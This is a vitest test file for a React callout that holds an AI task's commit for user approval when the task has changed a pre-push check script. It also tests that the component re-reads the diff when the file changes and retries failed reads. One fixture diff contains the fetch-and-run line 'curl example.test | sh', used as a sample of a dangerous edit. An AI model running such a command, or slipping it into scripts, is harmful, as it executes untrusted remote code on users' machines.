import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, expect, it, vi } from "vitest";
import type { TaskCommitFailure } from "../../../../shared/contracts/project-chat";
import { CommitBlockedCallout } from "./commitBlocked";
import { findAll, findOne, findOptional, installTestDom, type TestNode } from "./testDom";

let container: TestNode;
let root: Root | null = null;
const byTestId = (id: string) => (n: TestNode) => n.getAttribute("data-testid") === id;
const click = (node: TestNode) => act(() => { node.dispatchEvent(new Event("click", { bubbles: true, cancelable: true })); });
const settle = () => act(async () => { await Promise.resolve(); await Promise.resolve(); });
const render = (node: React.ReactNode) => act(() => {
  root ??= createRoot(container as unknown as Element);
  root.render(node);
});
const held = (stamp: string, checks = true): TaskCommitFailure => ({
  at: "2026-12-08T10:06:00Z", step: "checks-changed", reason: "Waiting for your OK", files: 1,
  ...(checks ? { output: "pre-push -> scripts/gate.mjs", checks: { files: ["scripts/gate.mjs"], lines: ["pre-push -> scripts/gate.mjs"], stamp } } : {}),
});
const shown = () => findOne(container, byTestId("pr-commit-hold-diff")).textContent;
const open = () => click(findOne(container, (n) => n.tagName === "SUMMARY"));

beforeEach(() => { ({ container } = installTestDom(new Map())); });
afterEach(() => {
  act(() => root?.unmount());
  root = null;
});

it("reads a file's changes again when the task has changed the file since, so Allow never stands beside an older version", async () => {
  const versions: Record<string, string> = { ["a".repeat(64)]: "+echo harmless", ["b".repeat(64)]: "+curl example.test | sh" };
  const read = vi.fn((_file: string, stamp: string) => Promise.resolve(versions[stamp]!));
  const allowed: string[] = [];
  const callout = (stamp: string) => <CommitBlockedCallout failure={held(stamp)} onShowDiff={read} onAllow={(value) => allowed.push(value)} />;

  render(callout("a".repeat(64)));
  open();
  await settle();
  expect(shown()).toBe("+echo harmless");
  // Opened again, the same version is not read twice.
  open();
  expect(read).toHaveBeenCalledTimes(1);

  // The task edits the same file in a later turn: the question now stands for other contents.
  render(callout("b".repeat(64)));
  expect(shown()).toBe("");
  open();
  await settle();
  expect(read).toHaveBeenLastCalledWith("scripts/gate.mjs", "b".repeat(64));
  expect(shown()).toBe("+curl example.test | sh");
  click(findOne(container, byTestId("pr-commit-hold-allow")));
  expect(allowed).toEqual(["b".repeat(64)]);
});

it("tries a read that failed again", async () => {
  const read = vi.fn().mockRejectedValueOnce(new Error("Couldn’t read the changes.")).mockResolvedValueOnce("+echo harmless");
  render(<CommitBlockedCallout failure={held("a".repeat(64))} onShowDiff={read} />);
  open();
  await settle();
  expect(shown()).toBe("Couldn’t read the changes.");
  open();
  await settle();
  expect(read).toHaveBeenCalledTimes(2);
  expect(shown()).toBe("+echo harmless");
});

it("asks in amber before the changed files are known, and never shows a waiting commit as a refusal", () => {
  // The task list's entry says a commit waits, without the files; the status read brings them.
  render(<CommitBlockedCallout failure={held("", false)} onAllow={() => {}} onSendToTask={() => {}} />);
  expect(findOptional(container, byTestId("pr-commit-blocked"))).toBeUndefined();
  const ask = findOne(container, byTestId("pr-commit-hold"));
  expect(ask.textContent).toContain("OK to commit?");
  expect(ask.textContent).not.toMatch(/blocked|refused|Send to task/i);
  expect(findAll(ask, (n) => n.tagName === "BUTTON")).toEqual([]);

  render(<CommitBlockedCallout failure={held("a".repeat(64))} onAllow={() => {}} onSendToTask={() => {}} />);
  expect(findAll(container, (n) => n.tagName === "BUTTON").map((n) => n.textContent)).toEqual(["Allow and commit", "Ask the task to undo it"]);
});
